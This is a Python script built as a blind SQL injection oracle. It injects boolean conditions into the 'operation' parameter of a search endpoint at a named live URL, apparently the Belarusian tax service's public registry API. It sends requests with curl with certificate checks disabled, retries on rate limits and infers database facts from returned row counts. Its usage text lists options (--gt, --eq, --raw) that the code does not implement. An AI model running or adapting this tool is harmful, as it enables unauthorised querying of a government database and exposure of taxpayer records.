"""Boolean oracle over the `operation` injection in SearchDataAction.

The injected fragment is placed in the WHERE clause of the payerseek query, so an
arbitrary condition can be evaluated and the verdict read from the row count:

    operation = "= 'x' OR (<condition>) OR '1' ="
    ->  ... WHERE <column> = 'x' OR (<condition>) OR '1' = <bind>

`col = 'x'` matches nothing and `'1' = <bind>` is false for a non-numeric name,
so the response carries every row when the condition is true and none when it is
false.

Usage:
  python3 tools/grp/oracle.py "SELECT COUNT(*) FROM ALL_TABLES" --gt 100
  python3 tools/grp/oracle.py --raw "SYS_CONTEXT('USERENV','CURRENT_SCHEMA')" --eq API_MNS_PORTAL
"""
import argparse
import json
import subprocess
import sys
import time

URL = "https://grp.nalog.gov.by/api/grp-public/grp/dispatch/SearchDataAction"


def run(op, name="Владимир", unp="100235551", tries=6):
    body = json.dumps({"unp": unp, "name": name, "operation": op}, ensure_ascii=False)
    for _ in range(tries):
        p = subprocess.run(
            ["curl", "-sSk", "-m", "60", "-X", "POST", "-H", "Content-Type: application/json",
             "-d", body, URL],
            capture_output=True,
        )
        raw = p.stdout
        if raw.startswith(b"Too many"):
            time.sleep(3.0)
            continue
        try:
            doc = json.loads(raw)
        except Exception:
            return {"status": "non-json", "raw": raw[:160].decode("utf-8", "replace")}
        if doc.get("status") == 500:
            return {"status": 500}
        if doc.get("status") == 400:
            return {"status": 400, "message": str(doc.get("message"))[:100]}
        rows = doc.get("payerSeeks") or []
        return {"status": 200, "rows": len(rows)}
    return {"status": "429"}


def truth(cond, name="Владимир", unp="100235551"):
    """True when the condition holds in the database."""
    op = f"= 'x' OR ({cond}) OR '1' ="
    res = run(op, name=name, unp=unp)
    if res.get("status") == 500:
        return None, res
    return res.get("rows", 0) > 0, res


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("condition", help="SQL boolean expression")
    ap.add_argument("--name", default="Владимир")
    ap.add_argument("--unp", default="100235551")
    args = ap.parse_args()

    verdict, res = truth(args.condition, name=args.name, unp=args.unp)
    if verdict is None:
        print(json.dumps({"condition": args.condition, "result": "error", "detail": res},
                         ensure_ascii=False))
        return 1
    print(json.dumps({"condition": args.condition, "result": "TRUE" if verdict else "FALSE",
                      "rows": res.get("rows")}, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
